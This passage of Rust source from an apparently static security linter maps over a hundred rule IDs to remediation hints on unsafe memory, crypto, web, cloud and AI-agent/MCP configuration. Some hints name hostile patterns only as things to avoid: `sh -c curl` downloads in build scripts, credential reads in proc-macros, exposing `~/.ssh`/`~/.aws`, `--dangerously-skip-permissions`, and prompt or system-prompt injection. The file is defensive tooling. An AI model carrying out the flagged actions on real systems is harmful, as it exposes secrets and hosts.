        RuleId::DanglingLocalPtrReturn => {
            "Return an owned value (`Box<T>`, `Vec<T>`, `String`) instead of a raw pointer to a local stack variable."
        }
        RuleId::UnsafeCellAliasingMut => {
            "Ensure mutable borrows from `UnsafeCell`/raw pointers are strictly disjoint in lifetime or use `RefCell`/`Mutex`."
        }
        RuleId::UnsafeIntToEnumTransmute => {
            "Implement `TryFrom<u8>` / `num_enum::TryFromPrimitive` to validate enum discriminants instead of `mem::transmute`."
        }
        RuleId::UnsafeVecFromRawParts => {
            "Validate `len <= cap`, alignment and allocator provenance before `Vec::from_raw_parts`, or copy from a safe slice."
        }
        RuleId::BoxIntoRawWithoutReclaim => {
            "Keep ownership inside RAII types (`Box`/`Arc`) or ensure a matching `Box::from_raw` reclaim executes on all paths."
        }
        RuleId::FfiUncheckedBufferCopy => {
            "Replace unbounded C string functions with Rust safe slice APIs or length-bounded `strncpy`/`snprintf` with NUL checks."
        }
        RuleId::ZeroSizeGlobalAllocUb => {
            "Guard `if layout.size() == 0 { return NonNull::dangling().as_ptr(); }` before calling `std::alloc::alloc`."
        }
        RuleId::UnsafePtrReplaceUninit => {
            "Initialize memory using `ptr::write` or `MaybeUninit::write` before reading or replacing values."
        }
        RuleId::UntrustedExternFunctionPointer => {
            "Dispatch through a safe static `match` or trait-object table instead of transmuting integers into function pointers."
        }
        RuleId::UnsafePinGetUncheckedMut => {
            "Never move out of a pinned struct with `mem::swap`/`mem::replace`; use `pin-project-lite` for safe projections."
        }
        RuleId::AtomicPtrDerefWithoutSync => {
            "Use `Ordering::Acquire` on `AtomicPtr::load` (paired with `Ordering::Release` on store) before dereferencing."
        }
        RuleId::TarUncheckedLinkEntry => {
            "Inspect `entry.header().entry_type()` and reject `Symlink`/`Link` entries or verify targets stay inside destination root."
        }
        RuleId::ZipUncheckedDecompressedSize => {
            "Check `entry.size() <= MAX_ENTRY_BYTES` and wrap readers with `.take(MAX_ENTRY_BYTES)` before `io::copy`."
        }
        RuleId::PathNullByteInjection => {
            "Reject strings containing `\\0` (`if s.contains('\\0') { return Err(...); }`) before passing to OS/FFI path APIs."
        }
        RuleId::PrivateKeyWorldReadablePerms => {
            "Restrict private key and `.env` file permissions to owner-only (`Permissions::from_mode(0o600)`)."
        }
        RuleId::UnsafeMmapExternalFile => {
            "Read untrusted or mutable files via standard `fs::read`/`BufReader` rather than `memmap2::Mmap::map`."
        }
        RuleId::UntrustedPickleDeser => {
            "Replace Python pickle with `safetensors` or bounded JSON/CBOR for untrusted data and ML weight artifacts."
        }
        RuleId::DirectoryListingEnabled => {
            "Remove `.show_files_listing()` so static file servers return `403`/`404` on directory paths."
        }
        RuleId::ShortCryptoKeyMaterial => {
            "Use at least 256-bit (32-byte) high-entropy keys loaded from environment variables or a KMS."
        }
        RuleId::StreamCipherNonceReuse => {
            "Generate a fresh random nonce from `OsRng` per message and prefer authenticated AEAD (`ChaCha20Poly1305`/`Aes256Gcm`)."
        }
        RuleId::WeakEcdsaOrDhGroup => {
            "Use modern curves (Ed25519, X25519, P-256, P-384) or >= 2048-bit DH parameters."
        }
        RuleId::InsecureTlsSkipHostname => {
            "Keep TLS hostname verification enabled (`set_verify_hostname(true)`) on all production TLS clients."
        }
        RuleId::SessionNotRegeneratedOnLogin => {
            "Call `session.renew()` / `session.cycle_id()` immediately upon successful authentication to prevent session fixation."
        }
        RuleId::JwtUnverifiedHeaderTrust => {
            "Validate `header.kid` against a strict static allowlist or in-memory JWKS map; never pass `kid` to SQL, FS or HTTP sinks."
        }
        RuleId::SetUidRootOrDropFail => {
            "Check the return value of `setuid`/`setgid` (`if unsafe { libc::setuid(uid) } != 0 { abort(); }`) and avoid escalating to UID 0."
        }
        RuleId::SensitivePiiInLogs => {
            "Mask or omit regulated PII fields (`ssn`, `credit_card`, `cvv`, `iban`) before writing log records."
        }
        RuleId::InsecureReleaseProfileConfig => {
            "Keep `[profile.release]` optimized (`opt-level = 3` or `\"s\"`/`\"z\"`) with `debug-assertions = false`."
        }
        RuleId::SeaOrmRawExprInjection => {
            "Use typed `Expr::col(...).eq(val)` or `Statement::from_sql_and_values(backend, \"SELECT ... $1\", [val.into()])` instead of formatting into `Expr::cust`."
        }
        RuleId::WebFrameworkBodyLimitDisabled => {
            "Set a strict finite body limit (e.g. `1024 * 1024` / `1.mebibytes()`) rather than `u64::MAX`, `usize::MAX` or `ByteUnit::max_value()`."
        }
        RuleId::WebFrameworkWildcardCors => {
            "Configure an explicit allowlist of trusted origins (`allow_origin(\"https://app.example.com\")`) whenever `allow_credentials(true)` is enabled."
        }
        RuleId::WebFrameworkInsecureProxyTrust => {
            "Use `ConnectInfo<SocketAddr>`, `SecureClientIp` or configure an explicit trusted reverse-proxy CIDR allowlist before trusting forwarded IP headers."
        }
        RuleId::WebStaticDirRootExposure => {
            "Serve only a dedicated public asset directory (`ServeDir::new(\"./public\")` / `\"assets\"`), never `.`, `..` or `/`."
        }
        RuleId::UnboundedPaginationLimit => {
            "Clamp user-supplied pagination parameters with `.clamp(1, 100)` or `.min(MAX_PAGE_SIZE)` before passing to ORM `.limit()`/`.paginate()`."
        }
        RuleId::UnboundedMultipartUploadLoop => {
            "Stream multipart fields via `.chunk().await`, cap total uploaded bytes and reject excessive field counts."
        }
        RuleId::UnprotectedSessionCookieJar => {
            "Use `SignedCookieJar`/`PrivateCookieJar` and explicitly set `.http_only(true)`, `.secure(true)` and `.same_site(SameSite::Lax)` on session cookies."
        }
        RuleId::RedisLuaEvalInjection => {
            "Keep Redis Lua scripts compile-time static (`redis::Script::new(\"return redis.call('GET', KEYS[1])\")`) and pass untrusted data strictly via `.key()`/`.arg()`."
        }
        RuleId::RedisRawRespInjection => {
            "Pass fixed literal command names to `redis::cmd(\"GET\")` and bind user values with typed `.arg(...)` calls instead of building raw RESP frames."
        }
        RuleId::MongoDbOperatorInjection => {
            "Avoid `$where`/`$function` on untrusted data, escape regex inputs with `regex::escape(...)` and map untrusted fields to typed scalar BSON values."
        }
        RuleId::LdapDnInjection => {
            "Escape untrusted RDN values with `ldap3::dn_escape(...)` before formatting LDAP Distinguished Names."
        }
        RuleId::KafkaUnencryptedBrokerConfig => {
            "Configure `security.protocol = sasl_ssl` (or `ssl`) with `enable.ssl.certificate.verification = true` and hostname verification enabled."
        }
        RuleId::KafkaUnauthenticatedBrokerConfig => {
            "Enable SASL (`sasl.mechanisms`, `sasl.username`, `sasl.password`) or mTLS (`ssl.certificate.location`) for all remote Kafka brokers."
        }
        RuleId::AmqpUnencryptedBrokerConnection => {
            "Use `amqps://` with TLS certificate verification when connecting to remote AMQP/RabbitMQ brokers."
        }
        RuleId::RedisCleartextRemoteConnection => {
            "Use `rediss://` TLS connections for all remote Redis/Valkey endpoints outside localhost."
        }
        RuleId::MiniJinjaMacroSsti => {
            "Pass a compile-time static template string to `minijinja::render!(\"Hello {{ name }}\", name => val)` and supply untrusted values strictly as context variables."
        }
        RuleId::AskamaRawSafeFilterXss => {
            "Remove `|safe` / `escape = \"none\"` so Askama auto-escapes HTML, or sanitize HTML first with `ammonia::clean(...)`."
        }
        RuleId::TemplateAutoEscapeDisabled => {
            "Keep HTML auto-escaping enabled (`autoescape_on(vec![\".html\"])`, `handlebars::html_escape`, `AutoEscape::Html`)."
        }
        RuleId::HandlebarsTripleStacheRawXss => {
            "Replace triple-stache `{{{ expr }}}` with auto-escaped double-stache `{{ expr }}` or sanitize input through `ammonia::clean(...)`."
        }
        RuleId::LlmOutputToSqlInjection => {
            "Never execute raw LLM-generated SQL strings; have the model emit structured JSON parameters validated against a schema and bound via `.bind(...)`."
        }
        RuleId::LlmOutputToSsrf => {
            "Validate LLM-generated URLs with a dominating SSRF egress guard (`validate_ssrf_url`) blocking private, loopback and metadata IP ranges."
        }
        RuleId::OnnxCustomOpsLibraryExec => {
            "Avoid loading untrusted custom operator libraries and verify cryptographic SHA-256 digests before loading ONNX or GGUF model artifacts."
        }
        RuleId::McpStdioTransportCommandInjection => {
            "Spawn MCP stdio servers exclusively from a hardcoded static binary allowlist rather than user-controlled command strings."
        }
        RuleId::McpResourceReadUnvalidatedUri => {
            "Match MCP resource URIs against an explicit allowlist or enforce canonical workspace containment and SSRF egress validation."
        }
        RuleId::McpSseMissingOriginValidation => {
            "Validate the HTTP `Origin` header against an explicit trusted-origin allowlist before establishing MCP SSE / Streamable HTTP streams."
        }
        RuleId::RigAgentUnboundedMultiTurn => {
            "Clamp `.multi_turn(turns.min(MAX_TURNS))` to a small bounded constant (<= 20) to prevent runaway agent execution."
        }
        RuleId::RagVectorSearchUnscopedTenant => {
            "Attach a mandatory authenticated tenant/namespace filter (`.filter(...)` / `.namespace(...)`) to every RAG vector store search."
        }
        RuleId::MaybeUninitSliceAssumeInitUb => {
            "Initialize every element via `.write(...)` or `.fill(...)` before calling `assume_init` / `slice_assume_init_ref` / `array_assume_init`."
        }
        RuleId::PinNewUncheckedStackMoveUb => {
            "Use `Box::pin(val)` or `std::pin::pin!(val)`, or immediately shadow the stack variable (`let x = unsafe { Pin::new_unchecked(&mut x) };`)."
        }
        RuleId::SliceFromRawPartsNullPtrUb => {
            "Check `if ptr.is_null() { return &[]; }` before `slice::from_raw_parts`, and use `NonNull::dangling().as_ptr()` for zero-length slices."
        }
        RuleId::CStringFromRawForeignPtrUb => {
            "Only pass pointers returned by `CString::into_raw()` to `CString::from_raw()`; use `CStr::from_ptr()` for borrowed or foreign C strings."
        }
        RuleId::TransmuteLifetimeExtensionUb => {
            "Remove lifetime-extending `mem::transmute`; return owned data (`String`, `Vec`, `Arc`) or properly bounded references."
        }
        RuleId::TransmuteRawPtrToRefUb => {
            "Use `unsafe { ptr.as_ref() }` / `ptr.as_mut()` with explicit null and alignment checks instead of `mem::transmute`."
        }
        RuleId::UnsafeSendSyncRawPtrStruct => {
            "Wrap shared interior-mutable state in `Arc<Mutex<T>>`, `Arc<RwLock<T>>` or atomics rather than forcing `Send`/`Sync` on `Rc`/`RefCell`/`*mut`."
        }
        RuleId::TransmuteCopySizeMismatchUb => {
            "Use safe widening conversions (`u64::from(x)`) or `bytemuck` instead of `mem::transmute_copy` across different type sizes."
        }
        RuleId::BuildScriptShellOrExecDownload => {
            "Do not run shell downloads (`sh -c curl ...`) in `build.rs`; vendor audited sources or use pure-Rust build helpers."
        }
        RuleId::ProcMacroHostFsWriteOrSecretRead => {
            "Keep proc-macros pure token transformations with zero host filesystem writes or credential reads."
        }
        RuleId::CargoPatchUnpinnedOrHttpHijack => {
            "Pin `[patch]` overrides to immutable 40-char git `rev` hashes over `https://` or local in-workspace crate paths."
        }
        RuleId::AiSdkHardcodedApiKeyLiteral => {
            "Load AI provider API keys from environment variables (`Client::from_env()` / `std::env::var(...)`) instead of hardcoded literals."
        }
        RuleId::EnvSetVarMultithreadedUb => {
            "Pass configuration via typed structs or child `Command::env(...)` instead of mutating global process environment with `std::env::set_var` / `remove_var`."
        }
        RuleId::FloatMoneyArithmetic => {
            "Represent currency using `rust_decimal::Decimal` or exact integer minor units (`i64`/`u64` cents or `u128` wei) instead of `f32`/`f64`."
        }
        RuleId::NonCryptoRngForKeygen => {
            "Use `rand_core::OsRng`, `rand::rngs::SysRng`, `getrandom::getrandom` or `ring::rand::SystemRandom` for keys, nonces and salts."
        }
        RuleId::MissingZeroizeOnKeyStruct => {
            "Annotate key and wallet structs with `#[derive(Zeroize, ZeroizeOnDrop)]` or wrap sensitive buffers in `zeroize::Zeroizing<T>` / `secrecy::SecretBox<T>`."
        }
        RuleId::JwtMissingAudOrIssValidation => {
            "Keep `validation.validate_aud = true` and explicitly pin expected audiences and issuers with `.set_audience(&[...])` and `.set_issuer(&[...])`."
        }
        RuleId::WeakPasswordKdfParams => {
            "Use Argon2id with at least 19,456 KiB (16+ MiB) memory cost, bcrypt cost >= 12, scrypt `log_n >= 15` or PBKDF2-HMAC-SHA256 with >= 600,000 iterations."
        }
        RuleId::RustlsInsecureAlpnOrMinProtocol => {
            "Use `rustls::ClientConfig::builder()` default TLS 1.2/1.3 protocol versions, standard WebPKI certificate verification and strict ALPN negotiation."
        }
        RuleId::EcdsaNoncePredictableOrReuse => {
            "Use RFC 6979 deterministic ECDSA signing (`signing_key.sign(msg)`) or fresh OS entropy (`OsRng`) per signature; never reuse or hardcode nonces."
        }
        RuleId::RsaPkcs1v15BleichenbacherPadding => {
            "Replace `Pkcs1v15Encrypt` / `Padding::PKCS1` encryption with `rsa::Oaep::new::<sha2::Sha256>()` or modern hybrid AEAD (`X25519 + AES-GCM`)."
        }
        RuleId::UncheckedArithmeticFinancialOverflow => {
            "Use `.checked_add()`, `.checked_sub()`, `.checked_mul()` or `.saturating_*()` on financial balances, fees and Web3 token amounts."
        }
        RuleId::PlaintextPrivateKeyFileWrite => {
            "Encrypt keys on disk (PKCS#8 encrypted PEM / KMS / OS keyring) and create key files atomically with `OpenOptions::new().mode(0o600)`."
        }
        RuleId::WasmtimeNoFuelOrEpochLimit => {
            "Enable `config.consume_fuel(true)` with `store.set_fuel(...)` or `config.epoch_interruption(true)` with a deadline ticker before executing guest modules."
        }
        RuleId::WasiPreopenRootDirEscape => {
            "Preopen only a fixed, dedicated sandbox subdirectory with minimal `DirPerms`/`FilePerms`; never pass untrusted input or host root `/` to `preopened_dir`."
        }
        RuleId::WasmUnboundedLinearMemory => {
            "Attach a `wasmtime::ResourceLimiter` via `store.limiter(...)` with `StoreLimitsBuilder::new().memory_size(...)` and cap `MemoryType` maximum pages."
        }
        RuleId::UnsafeMmioUnboundedOffset => {
            "Validate MMIO register offsets against a compile-time register map or hardware region bound (`if offset >= MMIO_LEN { return Err(...); }`) before volatile access."
        }
        RuleId::InlineAsmUntrustedInput => {
            "Never feed unvalidated runtime inputs into inline assembly; validate against strict enums/bounds or replace with safe Rust intrinsics."
        }
        RuleId::UnsafeExternStaticMutAlias => {
            "Replace `static mut` with `Atomic*`, `Mutex<T>`, `OnceLock<T>` or `critical_section::Mutex` instead of aliasing mutable statics across async/thread tasks."
        }
        RuleId::EbpfUncheckedMapLookupDeref => {
            "Always handle `Option`/null from eBPF map lookups (`let Some(ptr) = unsafe { MAP.get_ptr_mut(&key) } else { return Ok(0); };`) and check `!ptr.is_null()` before deref."
        }
        RuleId::NoStdPanicInInterruptHandler => {
            "Avoid `.unwrap()`, `.expect()` and `panic!()` in interrupt handlers; propagate errors via `if let`/`match` or use lock-free ring buffers."
        }
        RuleId::AsyncGraphqlMissingDepthOrComplexityLimit => {
            "Construct schemas via `Schema::build(Query, Mutation, Subscription).limit_depth(12).limit_complexity(200).finish()` instead of unbounded builders or `Schema::new`."
        }
        RuleId::AsyncGraphqlIntrospectionInProd => {
            "Call `.disable_introspection()` on production `async-graphql` schemas and guard `GraphiQLSource`/playground routes behind `cfg!(debug_assertions)` or admin auth."
        }
        RuleId::TonicMissingMaxDecodingMessageSize => {
            "Configure `.max_decoding_message_size(4 * 1024 * 1024)` (or an explicit bounded size <= 64 MiB) on every Tonic gRPC server service."
        }
        RuleId::TonicReflectionUnauthenticated => {
            "Guard `tonic_reflection` behind `InterceptedService::new(reflection, check_auth)`, an auth Tower layer or `cfg!(debug_assertions)`."
        }
        RuleId::KubeRbacWildcardPrivilege => {
            "Replace wildcard `*` verbs/resources and `cluster-admin` bindings with explicit least-privilege Kubernetes RBAC `PolicyRule` entries."
        }
        RuleId::KubePodHostNetworkOrHostPath => {
            "Remove `host_path`, `host_pid`, `host_ipc` and `run_as_user: Some(0)`; use `empty_dir`/PVC volumes and `run_as_non_root: Some(true)`."
        }
        RuleId::AwsS3PresignedUrlExcessiveExpiry => {
            "Limit `PresigningConfig::expires_in(...)` to short lifetimes (e.g. 5 to 60 minutes, maximum 24 hours / 86,400 seconds)."
        }
        RuleId::AwsSdkTlsVerificationDisabled => {
            "Use `https://` endpoints with default AWS SDK TLS certificate verification; restrict `http://` custom endpoints strictly to localhost development."
        }
        RuleId::SqlxPoolUnboundedMaxConnections => {
            "Set a bounded `.max_connections(...)` (typically 10 to 100, <= 500) and explicit `.acquire_timeout(Duration::from_secs(5))` on DB connection pools."
        }
        RuleId::UnboundedRegexOrGlobInput => {
            "Escape untrusted pattern input with `glob::Pattern::escape()` / `regex::escape()`, enforce length caps or restrict to an allowlist of safe patterns."
        }
        RuleId::AtomicRelaxedLockSyncBug => {
            "Use `Ordering::Acquire` on lock acquisition, `Ordering::Release` on unlock/publish and `Ordering::AcqRel` on RMW lock transitions."
        }
        RuleId::ManuallyDropDoubleDropOrLeak => {
            "Ensure `ManuallyDrop::drop` runs at most once per value (never combine with `take`/`into_inner`) and always reclaim or drop inside handlers."
        }
        RuleId::BoxOrArcFromRawDoubleFree => {
            "Pass only pointers returned by `Box::into_raw`/`Arc::into_raw`/`Rc::into_raw` (or pair `Arc::as_ptr` with `Arc::increment_strong_count`) to `from_raw`."
        }
        RuleId::StrFromUtf8UncheckedUntrusted => {
            "Validate untrusted network or file bytes with `std::str::from_utf8(&bytes)?` / `String::from_utf8(bytes)?` instead of `from_utf8_unchecked`."
        }
        RuleId::NonZeroOrUnreachableUncheckedTainted => {
            "Use checked constructors (`NonZeroUsize::new(n)?`, `slice.get(i)?`, `Option::ok_or(...)?`) instead of `*_unchecked` on untrusted values."
        }
        RuleId::PtrCopyNonoverlappingOverlapUb => {
            "Use overlap-safe `std::ptr::copy` (`memmove`), `slice::copy_within` or disjoint slices from `split_at_mut` instead of `ptr::copy_nonoverlapping`."
        }
        RuleId::MemForgetMutexGuardDeadlock => {
            "Never call `mem::forget` on lock guards; let the guard drop naturally at scope exit or call `drop(guard)` explicitly."
        }
        RuleId::ThreadLocalRefCellBorrowAcrossAwait => {
            "Scope `RefCell::borrow()`/`borrow_mut()` strictly inside a synchronous block and drop the borrow guard before every `.await` point."
        }
        RuleId::AgentToolArbitraryEvalOrCodeExec => {
            "Never pass LLM output directly to an unsandboxed script engine; dispatch fixed allowlisted tools or enforce strict operation/memory/fuel sandboxes."
        }
        RuleId::VectorDbFilterInjection => {
            "Use typed vector DB filter builders (`Condition::matches`, typed `Filter`) or strict allowlisted/escaped values instead of `format!()` filter strings."
        }
        RuleId::UnvalidatedModelWeightDownload => {
            "Download model weights exclusively over `https://` and verify the SHA-256 or BLAKE3 digest against a pinned manifest before loading."
        }
        RuleId::AgentMemoryCrossTenantLeak => {
            "Key agent conversation memory strictly by authenticated `(tenant_id, user_id, session_id)` rather than sharing a process-global memory store."
        }
        RuleId::McpJsonRpcArgsToCommand => {
            "Validate MCP `tools/call` arguments against a strict static allowlist (`matches!`) and invoke fixed binaries without shell wrappers."
        }
        RuleId::McpJsonRpcArgsToFsTraversal => {
            "Canonicalize both the workspace root and requested MCP `tools/call` path, then enforce `resolved.starts_with(&workspace_root)` before filesystem I/O."
        }
        RuleId::McpJsonRpcArgsToSsrf => {
            "Validate MCP `tools/call` URLs against an explicit HTTPS host allowlist and reject loopback, RFC1918, link-local and cloud metadata IPs."
        }
        RuleId::McpJsonRpcArgsToSql => {
            "Bind MCP `tools/call` parameters via parameterized queries (`sqlx::query(\"...\").bind(arg)`) and map dynamic identifiers through a static `match`."
        }
        RuleId::HardcodedAgentPlatformKey => {
            "Load AI, LLM and agent platform keys (`ANTHROPIC_API_KEY`, `OPENAI_API_KEY`, `KLARION_API_KEY`) from environment variables or a secret manager."
        }
        RuleId::PromptTemplateFormatInjection => {
            "Compile prompt templates from static string literals and pass untrusted user or RAG inputs strictly as escaped context data variables."
        }
        RuleId::UnboundedJsonRpcStreamDeser => {
            "Bound stdio and SSE JSON-RPC frame readers with `.take(MAX_RPC_FRAME_BYTES)` or check buffer length per chunk before deserializing."
        }
        RuleId::McpConfigUnpinnedRemoteExec => {
            "Pin MCP server executables to locally audited binaries or exact immutable package versions (`@scope/pkg@1.2.3`, `pkg==1.2.3`, `@sha256:...`) without unpinned `-y` auto-install."
        }
        RuleId::McpConfigPlaintextEnvSecret => {
            "Replace plaintext secrets in `.mcp.json` `env` and `headers` with environment variable interpolation (`${API_KEY}`) or OS keychain references."
        }
        RuleId::McpConfigShellInterpolatedCommand => {
            "Invoke the MCP server binary directly (`\"command\": \"/usr/local/bin/mcp-server\"`) with discrete `args` array elements instead of `sh -c` or `cmd /c`."
        }
        RuleId::McpConfigUnicodeTagSmuggling => {
            "Strip invisible Unicode Tag (`U+E0000..U+E007F`), Variation Selector Supplement and bidirectional control characters from all MCP configs and tool descriptions."
        }
        RuleId::McpConfigNonTlsRemoteUrl => {
            "Connect to remote MCP servers exclusively over TLS (`https://` or `wss://`); restrict cleartext `http://` to `127.0.0.1` / `localhost`."
        }
        RuleId::McpConfigBroadHostPathExposure => {
            "Scope MCP filesystem arguments to a single project subdirectory and never mount `/`, `~/.ssh`, `~/.aws`, `~/.claude` or pass `--dangerously-skip-permissions`."
        }
        RuleId::McpSamplingUnvalidatedPrompt => {
            "Require explicit human-in-the-loop confirmation and strip server-controlled `system_prompt` overrides before executing MCP `sampling/createMessage` requests."
        }
        RuleId::McpTokenPassthroughConfusedDeputy => {
            "Validate inbound MCP tokens solely for your MCP server's audience and mint a separate scoped upstream credential rather than forwarding client `Authorization` headers."
        }
        RuleId::AgentSubprocessEnvInheritance => {
            "Call `.env_clear()` on child `Command::new(...)` builders inside AI agent tools and explicitly pass only minimal non-secret environment variables (`PATH`, `LANG`)."
        }
        RuleId::NativeTlsAndQuicSkipVerify => {
            "Keep peer certificate chain and hostname verification enabled across `ureq`, `lettre`, `isahc`, `quinn` and `native_tls` clients."
        }
        RuleId::JwtInsecureUnverifiedPayloadUse => {
            "Verify the JWT cryptographic signature, algorithm, `exp`, `iss` and `aud` via `jsonwebtoken::decode` before deserializing or trusting any payload claims."
        }
        RuleId::UnsaltedFastHashOnPassword => {
            "Hash passwords exclusively with memory-hard `argon2::Argon2::default()` (`Argon2id`) and a unique 16-byte `OsRng` salt, never fast digests (`MD5`/`SHA-1`/`SHA-256`/`BLAKE3`)."
        }
        RuleId::TempFileNonAtomicCreationToctou => {
            "Create temporary files atomically with `tempfile::NamedTempFile::new()` or `OpenOptions::new().write(true).create_new(true).mode(0o600)`."
        }
        RuleId::UnboundedStreamReadToEndDos => {
            "Wrap network and request body readers in `std::io::Read::take(MAX_BYTES)` or `http_body_util::Limited::new(body, MAX_BYTES)` before reading to end."
        }
        RuleId::U64ToUsizeOrU32AllocTruncation => {
            "Convert 64-bit wire or file lengths via `usize::try_from(len_u64)?` and enforce `len <= MAX_ALLOC_BYTES` before allocating buffers."
        }
        RuleId::CStrFromPtrUnboundedOrNullUb => {
            "Check `if ptr.is_null() { return Err(...); }` before `CStr::from_ptr(ptr)`, or prefer bounded `CStr::from_bytes_until_nul(slice)` when buffer capacity is known."
        }
        RuleId::FromRawPartsMutNullOrUnalignedUb => {
            "Verify `!ptr.is_null()` and proper alignment (`ptr.is_aligned()`) before `slice::from_raw_parts_mut`, using `NonNull::dangling().as_ptr()` when `len == 0`."
        }
        RuleId::CorsOriginReflectionWithCredentials => {
            "Replace `AllowOrigin::mirror_request()` / unconditional `predicate` with a strict allowlist of exact trusted HTTPS origins (`AllowOrigin::list([...])`) when credentials are enabled."
        }
        RuleId::BincodeLengthPrefixAllocBomb => {
            "Deserialize untrusted `bincode` payloads strictly with bounded options (`bincode::DefaultOptions::new().with_limit(MAX_BYTES)` or `bincode::config::standard().with_limit::<MAX_BYTES>()`)."
        }
        RuleId::XmlOrYamlEntityAndAliasBomb => {
            "Cap untrusted XML and YAML readers with `.take(MAX_BYTES)`, disable DTD/entity expansion and bound YAML alias recursion depth."
        }
        RuleId::HkdfDomainSeparationCollision => {
            "Pass a distinct, non-empty domain-separation `info` label to every `Hkdf::expand` call (e.g. `b\"app-v1-enc-key\"` vs `b\"app-v1-mac-key\"`)."
        }
        RuleId::RustlsEarlyDataReplayUnchecked => {
            "Keep `max_early_data_size = 0` on state-mutating TLS 1.3 servers, or restrict 0-RTT strictly to idempotent GET requests backed by a bounded anti-replay strike register."
        }
        RuleId::UnboundedSpawnBlockingInLoop => {
            "Acquire a permit from a bounded `Arc<tokio::sync::Semaphore>` before calling `tokio::task::spawn_blocking` inside request loops."
        }
        RuleId::SecurityAuditChannelSilentDrop => {
            "Await bounded backpressure (`audit_tx.send(event).await?`) or fail closed / increment a monitored circuit-breaker metric when security audit logging fails."
        }
        RuleId::AwsStsAssumeRoleMissingExternalId => {
            "Require a verified per-tenant `.external_id(&tenant.sts_external_id)` and validate `role_arn` format when calling AWS STS `assume_role`."
        }
        RuleId::AwsImdsV1UnauthenticatedFetch => {
            "Use the official `aws-config` IMDSv2 client or first `PUT http://169.254.169.254/latest/api/token` and attach `X-aws-ec2-metadata-token`."
        }
        RuleId::KubeSecretExposedInContainerArgs => {
            "Mount Kubernetes `Secret` values as read-only tmpfs files (`secretVolumeSource`) or `envFrom` variables read by the binary rather than CLI `args`."
        }
        RuleId::TonicClientCleartextRemoteEndpoint => {
            "Connect to remote gRPC services over `https://` with `.tls_config(ClientTlsConfig::new().with_native_roots())?`."
        }
        RuleId::Http2UnboundedStreamsOrWindowSize => {
            "Set explicit finite HTTP/2 limits (e.g. `.http2_max_concurrent_streams(200)` and `.http2_max_frame_size(16_384)`)."
        }
        RuleId::ForwardedHostHeaderUrlPoisoning => {
            "Build external redirect, OAuth callback and password-reset URLs from a static configured `PUBLIC_BASE_URL`, never `X-Forwarded-Host`."
        }
        RuleId::UntrustedIntToRawPtrDereference => {
            "Never cast external integers into raw pointers; index into safe Rust slices/handles or map opaque IDs through an owned lookup table."
        }
        RuleId::FfiCAllocatorFreedByRustBoxOrVec => {
            "Copy foreign C heap buffers into a safe `Vec`/`String` and release the original pointer with `libc::free(ptr)` (or the library's dedicated destructor)."
        }
    }
}

fn field_type_is_redacted_debug(ty: &str, redacted_types: &HashSet<String>) -> bool {
    if redacted_types.is_empty() {
        return false;
    }
    let mut cur = ty.trim();
    loop {
        cur = cur.trim_start_matches('&').trim_start_matches("mut ").trim();
        let unwrapped = ["Option<", "Vec<", "Box<", "Arc<", "Rc<"]
            .iter()
            .find_map(|p| cur.strip_prefix(p).and_then(|s| s.strip_suffix('>')));
        match unwrapped {
            Some(inner) => cur = inner.trim(),
            None => break,
        }
    }
    let no_gen = cur.split('<').next().unwrap_or(cur).trim();
    let short = no_gen.rsplit("::").next().unwrap_or(no_gen);
    redacted_types.contains(short)
}
